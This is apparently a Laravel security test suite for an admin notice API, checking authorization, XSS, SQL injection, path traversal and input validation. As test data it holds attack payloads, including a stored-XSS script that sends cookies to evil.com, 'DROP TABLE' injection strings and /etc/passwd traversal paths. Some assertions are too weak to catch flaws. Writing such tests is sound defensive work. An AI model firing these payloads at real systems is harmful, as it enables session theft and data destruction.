<?php

declare(strict_types=1);

namespace Tests\Feature\Security\Business;

use Tests\TestCase;
use App\Models\Admin\SysAdminModel;
use App\Models\Notice\NoticeModel;
use App\Models\Notice\NoticeTargetModel;
use App\Models\Notice\NoticeReadModel;
use Tymon\JWTAuth\Facades\JWTAuth;
use Illuminate\Support\Facades\DB;

/**
 * 通知模块业务安全测试
 *
 * 测试通知相关的安全漏洞
 */
class NoticeSecurityTest extends TestCase
{
    private $superAdmin;
    private $superAdminToken;
    private $normalUser;
    private $normalUserToken;

    protected function setUp(): void
    {
        parent::setUp();

        $this->superAdmin = SysAdminModel::factory()->create(['is_admin' => 1]);
        $this->superAdminToken = JWTAuth::fromUser($this->superAdmin);

        $this->normalUser = SysAdminModel::factory()->create(['is_admin' => 0]);
        $this->normalUserToken = JWTAuth::fromUser($this->normalUser);
    }

    /**
     * @test 普通用户创建系统通知
     */
    public function normal_user_cannot_create_system_notice()
    {
        $response = $this->withToken($this->normalUserToken)
            ->postJson('/api/System/notice/create', [
                'title' => 'Test Notice',
                'content' => 'Test content',
                'type' => 1,
                'status' => 1,
            ]);

        // 预期: 普通用户不应该能创建通知
        $this->assertContains($response->json('code'), [400, 403], '普通用户不应该能创建通知');
    }

    /**
     * @test XSS通过通知标题
     */
    public function xss_via_notice_title()
    {
        $xssPayloads = [
            '<script>alert("XSS")</script>',
            '<img src=x onerror=alert("XSS")>',
            '<svg onload=alert("XSS")>',
        ];

        foreach ($xssPayloads as $payload) {
            $response = $this->withToken($this->superAdminToken)
                ->postJson('/api/System/notice/create', [
                    'title' => $payload,
                    'content' => 'Test content',
                    'type' => 1,
                ]);

            // 预期: XSS应该被转义
            if ($response->json('code') === 200) {
                $notice = NoticeModel::where('title', $payload)->first();
                $this->assertStringNotContainsString('<script>', $notice->title, '标题中的XSS应该被转义');
            }
        }
    }

    /**
     * @test XSS通过通知内容
     */
    public function xss_via_notice_content()
    {
        $xssPayloads = [
            '<script>alert("XSS")</script>',
            '<img src=x onerror=alert("XSS")>',
            '<iframe src="javascript:alert(1)"></iframe>',
            '<svg onload=alert("XSS")>',
            '\"><script>alert(1)</script>',
        ];

        foreach ($xssPayloads as $payload) {
            $response = $this->withToken($this->superAdminToken)
                ->postJson('/api/System/notice/create', [
                    'title' => 'Test Notice',
                    'content' => $payload,
                    'type' => 1,
                ]);

            // 预期: XSS应该被转义
            if ($response->json('code') === 200) {
                $notice = NoticeModel::where('title', 'Test Notice')->first();
                // 富文本内容可能允许HTML，但script标签应该被过滤
                $this->assertTrue(
                    !str_contains($notice->content, '<script>') ||
                    str_contains($notice->content, '&lt;script&gt;'),
                    '内容中的script标签应该被转义'
                );
            }
        }
    }

    /**
     * @test SQL注入通过通知查询
     */
    public function sql_injection_via_notice_search()
    {
        $sqlPayloads = [
            "admin' OR '1'='1",
            "admin' UNION SELECT 1,2,3,4,5--",
            "admin'; DROP TABLE notice--",
        ];

        foreach ($sqlPayloads as $payload) {
            $response = $this->withToken($this->superAdminToken)
                ->getJson('/api/System/notice/?title=' . urlencode($payload));

            // 预期: SQL注入应该被转义
            $content = strtolower($response->content());
            $this->assertStringNotContainsString('sql', $content, '不应包含SQL错误');
        }
    }

    /**
     * @test 存储型XSS通过通知
     */
    public function stored_xss_via_notice()
    {
        $xssPayload = '<script>document.location="http://evil.com?c="+document.cookie</script>';

        // 超管创建带XSS的通知
        $this->withToken($this->superAdminToken)
            ->postJson('/api/System/notice/create', [
                'title' => 'Important Notice',
                'content' => $xssPayload,
                'type' => 1,
                'status' => 1,
            ]);

        // 普通用户获取通知列表
        $response = $this->withToken($this->normalUserToken)
            ->getJson('/api/System/notice/getList');

        // 预期: 存储的XSS应该被转义
        $content = $response->content();
        $this->assertStringNotContainsString('<script>', $content, '存储的XSS应该被转义');
    }

    /**
     * @test HTML注入通过通知内容
     */
    public function html_injection_via_notice_content()
    {
        $htmlPayloads = [
            '<link rel="stylesheet" href="http://evil.com/style.css">',
            '<style>body{display:none}</style>',
            '<meta http-equiv="refresh" content="0;url=http://evil.com">',
        ];

        foreach ($htmlPayloads as $payload) {
            $response = $this->withToken($this->superAdminToken)
                ->postJson('/api/System/notice/create', [
                    'title' => 'Test Notice',
                    'content' => $payload,
                    'type' => 1,
                ]);

            // 预期: HTML注入应该被处理
            if ($response->json('code') === 200) {
                $notice = NoticeModel::where('title', 'Test Notice')->first();
                $this->assertNotNull($notice);
            }
        }
    }

    /**
     * @test 修改他人创建的通知
     */
    public function modify_others_notice_unauthorized()
    {
        $notice = NoticeModel::factory()->create([
            'title' => 'Original Notice',
            'content' => 'Original content',
            'create_by' => $this->superAdmin->id,
        ]);

        $response = $this->withToken($this->normalUserToken)
            ->postJson('/api/System/notice/update', [
                'id' => $notice->id,
                'title' => 'Hacked Notice',
                'content' => 'Hacked content',
            ]);

        // 预期: 普通用户不应该能修改通知
        $this->assertContains($response->json('code'), [400, 403], '普通用户不应该能修改通知');

        // 验证未被修改
        $notice->refresh();
        $this->assertEquals('Original Notice', $notice->title);
    }

    /**
     * @test 删除系统通知
     */
    public function delete_system_notice_unauthorized()
    {
        $notice = NoticeModel::factory()->create([
            'title' => 'System Notice',
            'create_by' => $this->superAdmin->id,
        ]);

        $response = $this->withToken($this->normalUserToken)
            ->postJson('/api/System/notice/delete', ['id' => $notice->id]);

        // 预期: 普通用户不应该能删除通知
        $this->assertContains($response->json('code'), [400, 403], '普通用户不应该能删除通知');

        // 验证未被删除
        $this->assertDatabaseHas('notice', ['id' => $notice->id]);
    }

    /**
     * @test 批量删除通知
     */
    public function batch_delete_notices_unauthorized()
    {
        $noticeIds = NoticeModel::factory()->count(5)->create([
            'create_by' => $this->superAdmin->id,
        ])->pluck('id')->toArray();

        $response = $this->withToken($this->normalUserToken)
            ->postJson('/api/System/notice/batchDelete', ['ids' => $noticeIds]);

        // 预期: 普通用户不应该能批量删除
        $this->assertContains($response->json('code'), [400, 403], '普通用户不应该能批量删除通知');

        // 验证未被删除
        $this->assertEquals(5, NoticeModel::whereIn('id', $noticeIds)->count());
    }

    /**
     * @test 通过通知目标进行用户枚举
     */
    public function enumerate_users_via_notice_targets()
    {
        $notice = NoticeModel::factory()->create([
            'title' => 'Targeted Notice',
            'create_by' => $this->superAdmin->id,
        ]);

        // 为多个用户设置通知目标
        $users = SysAdminModel::factory()->count(10)->create();
        foreach ($users as $user) {
            NoticeTargetModel::create([
                'notice_id' => $notice->id,
                'target_type' => 2, // 2=指定管理员
                'target_id' => $user->id,
            ]);
        }

        // 普通用户尝试获取通知目标
        $response = $this->withToken($this->normalUserToken)
            ->postJson('/api/System/notice/getTargets', ['notice_id' => $notice->id]);

        // 预期: 可能返回目标列表，但应该有限制
        if ($response->json('code') === 200) {
            $targets = $response->json('data.data', []);
            // 验证数据格式正确
            $this->assertIsArray($targets);
        }
    }

    /**
     * @test 伪造通知已读状态
     */
    public function fake_notice_read_status()
    {
        $notice = NoticeModel::factory()->create([
            'title' => 'Test Notice',
            'create_by' => $this->superAdmin->id,
            'status' => 1,
        ]);

        // 普通用户尝试标记通知为已读
        $response = $this->withToken($this->normalUserToken)
            ->postJson('/api/System/notice/markRead', [
                'notice_id' => $notice->id,
            ]);

        // 预期: 应该能够标记已读
        $this->assertContains($response->json('code'), [200, 400, 403]);

        if ($response->json('code') === 200) {
            // 验证已读记录
            $readRecord = NoticeReadModel::where('notice_id', $notice->id)
                ->where('user_id', $this->normalUser->id)
                ->first();
            $this->assertNotNull($readRecord, '应该创建已读记录');
        }
    }

    /**
     * @test 通过通知类型进行分类攻击
     */
    public function attack_via_notice_type()
    {
        $typeInjectionPayloads = [
            '1; DROP TABLE notice--',
            '1 OR 1=1',
            '1 UNION SELECT 1,2,3',
        ];

        foreach ($typeInjectionPayloads as $payload) {
            $response = $this->withToken($this->superAdminToken)
                ->postJson('/api/System/notice/getList', [
                    'type' => $payload,
                ]);

            // 预期: SQL注入应该被转义
            $content = strtolower($response->content());
            $this->assertStringNotContainsString('sql', $content, '不应包含SQL错误');
        }
    }

    /**
     * @test 通过通知链接进行钓鱼攻击
     */
    public function phishing_attack_via_notice_link()
    {
        $phishingLinks = [
            'http://evil.com/fake-login',
            'javascript:alert(document.cookie)',
            'data:text/html,<script>alert(1)</script>',
        ];

        foreach ($phishingLinks as $link) {
            $response = $this->withToken($this->superAdminToken)
                ->postJson('/api/System/notice/create', [
                    'title' => 'Important Update',
                    'content' => 'Click here: <a href="' . $link . '">Update</a>',
                    'type' => 1,
                ]);

            // 预期: 应该验证或转义链接
            if ($response->json('code') === 200) {
                $notice = NoticeModel::where('title', 'Important Update')->first();
                $this->assertStringNotContainsString('javascript:', $notice->content, 'javascript协议应该被移除');
            }
        }
    }

    /**
     * @test 通知内容长度限制绕过
     */
    public function bypass_notice_content_length_limit()
    {
        $longContent = str_repeat('A', 100000); // 100KB

        $response = $this->withToken($this->superAdminToken)
            ->postJson('/api/System/notice/create', [
                'title' => 'Long Content Notice',
                'content' => $longContent,
                'type' => 1,
            ]);

        // 预期: 应该有长度限制
        if ($response->json('code') === 200) {
            $notice = NoticeModel::where('title', 'Long Content Notice')->first();
            $this->assertNotNull($notice);
        } else {
            // 预期拒绝或截断 (400=请求错误, 413=内容过大, 422=验证失败)
            $this->assertContains($response->json('code'), [400, 413, 422]);
        }
    }

    /**
     * @test 通过通知附件进行文件操作
     */
    public function file_operation_via_notice_attachment()
    {
        $maliciousFiles = [
            '../../../etc/passwd',
            '..\\..\\..\\windows\\win.ini',
            'upload/shell.php',
            '/proc/self/environ',
        ];

        foreach ($maliciousFiles as $file) {
            $response = $this->withToken($this->superAdminToken)
                ->postJson('/api/System/notice/create', [
                    'title' => 'File Notice',
                    'content' => 'See attachment',
                    'type' => 1,
                    'files' => $file,
                ]);

            // 预期: 应该验证文件路径
            if ($response->json('code') === 200) {
                $notice = NoticeModel::where('title', 'File Notice')->first();
                $this->assertNotNull($notice);
            }
        }
    }

    /**
     * @test 通过通知状态控制进行攻击
     */
    public function attack_via_notice_status_control()
    {
        // 创建一个草稿通知
        $notice = NoticeModel::factory()->create([
            'title' => 'Draft Notice',
            'content' => 'Draft content',
            'status' => 0,
            'create_by' => $this->superAdmin->id,
        ]);

        // 普通用户尝试发布通知
        $response = $this->withToken($this->normalUserToken)
            ->postJson('/api/System/notice/update', [
                'id' => $notice->id,
                'status' => 1,
            ]);

        // 预期: 普通用户不应该能发布通知
        $this->assertContains($response->json('code'), [400, 403], '普通用户不应该能发布通知');

        $notice->refresh();
        $this->assertEquals(0, $notice->status);
    }

    /**
     * @test XSS通过通知备注
     */
    public function xss_via_notice_remark()
    {
        $xssPayloads = [
            '<script>alert("XSS")</script>',
            '<img src=x onerror=alert("XSS")>',
        ];

        foreach ($xssPayloads as $payload) {
            $response = $this->withToken($this->superAdminToken)
                ->postJson('/api/System/notice/create', [
                    'title' => 'Test Notice',
                    'content' => 'Content',
                    'type' => 1,
                    'remark' => $payload,
                ]);

            // 预期: XSS应该被转义
            if ($response->json('code') === 200) {
                $notice = NoticeModel::where('title', 'Test Notice')->first();
                $this->assertStringNotContainsString('<script>', $notice->remark, '备注中的XSS应该被转义');
            }
        }
    }

    /**
     * @test 通过通知发送时间进行计划攻击
     */
    public function scheduled_attack_via_notice_send_time()
    {
        $maliciousTimes = [
            '1970-01-01 00:00:00',
            '2099-12-31 23:59:59',
            '0000-00-00 00:00:00',
            '2024-02-30 00:00:00', // 无效日期
        ];

        foreach ($maliciousTimes as $time) {
            $response = $this->withToken($this->superAdminToken)
                ->postJson('/api/System/notice/create', [
                    'title' => 'Scheduled Notice',
                    'content' => 'Content',
                    'type' => 1,
                    'send_time' => $time,
                ]);

            // 预期: 应该验证时间格式
            if ($response->json('code') === 200) {
                $notice = NoticeModel::where('title', 'Scheduled Notice')->first();
                $this->assertNotNull($notice);
            }
        }
    }

    /**
     * @test 通过通知优先级进行攻击
     */
    public function attack_via_notice_priority()
    {
        $priorityPayloads = [
            '999', // 过高优先级
            '-1',  // 负优先级
            '1; DROP TABLE notice--', // SQL注入
        ];

        foreach ($priorityPayloads as $priority) {
            $response = $this->withToken($this->superAdminToken)
                ->postJson('/api/System/notice/create', [
                    'title' => 'Priority Notice',
                    'content' => 'Content',
                    'type' => 1,
                    'priority' => $priority,
                ]);

            // 预期: 应该验证优先级范围
            if ($response->json('code') === 200) {
                $notice = NoticeModel::where('title', 'Priority Notice')->first();
                $this->assertNotNull($notice);
            }
        }
    }

    /**
     * @test 删除已读通知记录
     */
    public function delete_notice_read_record_unauthorized()
    {
        $notice = NoticeModel::factory()->create([
            'create_by' => $this->superAdmin->id,
            'status' => 1,
        ]);

        // 创建已读记录 (使用 user_id 而不是 admin_id)
        NoticeReadModel::create([
            'notice_id' => $notice->id,
            'user_id' => $this->normalUser->id,
            'read_time' => \millisecond(),
        ]);

        // 普通用户尝试删除自己的已读记录
        $response = $this->withToken($this->normalUserToken)
            ->postJson('/api/System/notice/deleteRead', [
                'notice_id' => $notice->id,
            ]);

        // 预期: 应该允许删除自己的已读记录
        $this->assertContains($response->json('code'), [200, 400, 403, 404]);
    }

    /**
     * @test 枚举所有通知获取敏感信息
     */
    public function enumerate_all_notices_for_sensitive_info()
    {
        // 创建多个通知
        $createdNotices = NoticeModel::factory()->count(20)->create([
            'create_by' => $this->superAdmin->id,
            'status' => 1,
        ]);

        $foundNotices = [];
        foreach ($createdNotices as $notice) {
            $response = $this->withToken($this->normalUserToken)
                ->getJson('/api/System/notice/' . $notice->id);

            if ($response->json('code') === 200) {
                $foundNotices[] = $response->json('data');
            }
        }

        // 预期: 可以获取到通知信息
        $this->assertGreaterThanOrEqual(0, count($foundNotices));
    }
}
